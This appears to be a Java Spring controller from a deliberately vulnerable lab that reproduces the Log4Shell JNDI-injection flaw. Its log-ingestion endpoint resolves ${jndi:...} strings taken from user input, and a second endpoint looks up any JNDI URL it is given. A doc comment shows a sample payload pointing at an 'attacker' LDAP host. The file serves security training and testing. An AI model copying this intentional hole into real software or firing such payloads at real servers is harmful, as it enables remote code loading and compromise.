package com.jndilab.vuln.controller;

import com.jndilab.vuln.model.LogEntry;
import com.jndilab.vuln.service.JndiLookupService;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.web.bind.annotation.*;

import javax.naming.NamingException;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * Business scenario: Log ingestion and processing pipeline.
 * Simulates Log4j-style ${jndi:...} interpolation vulnerability.
 *
 * Real-world analogue: systems that process log messages and resolve
 * JNDI lookups embedded in log data (CVE-2021-44228 pattern).
 */
@RestController
@RequestMapping("/api/logs")
public class LogController {

    @Autowired
    private JndiLookupService jndiService;

    // Matches ${jndi:ldap://...} or ${jndi:rmi://...} or ${jndi:dns://...}
    private static final Pattern JNDI_PATTERN =
            Pattern.compile("\\$\\{jndi:([^}]+)\\}");

    /**
     * POST /api/logs
     * Body: {"level":"INFO","message":"User ${jndi:ldap://attacker/Evil} logged in","source":"auth"}
     */
    @PostMapping
    public String ingestLog(@RequestBody LogEntry entry) {
        String message = entry.getMessage();
        Matcher matcher = JNDI_PATTERN.matcher(message);

        StringBuilder processed = new StringBuilder(message);
        while (matcher.find()) {
            String jndiUrl = matcher.group(1);
            try {
                Object result = jndiService.direct(jndiUrl);
                // Replace the JNDI placeholder with the lookup result
                int start = matcher.start();
                int end = matcher.end();
                processed.replace(start, end, result != null ? result.toString() : "null");
                matcher.reset(processed);
            } catch (NamingException e) {
                processed.append(" [JNDI-ERROR: ").append(e.getMessage()).append("]");
            }
        }

        return "Log processed: " + processed.toString();
    }

    /**
     * GET /api/logs/lookup?msg=xxx
     * Simplified: directly look up whatever JNDI URL is passed.
     */
    @GetMapping("/lookup")
    public String logLookup(@RequestParam String msg) {
        try {
            Object result = jndiService.direct(msg);
            return "Lookup ok: " + result;
        } catch (NamingException e) {
            return "Lookup failed: " + e.getMessage();
        }
    }
}
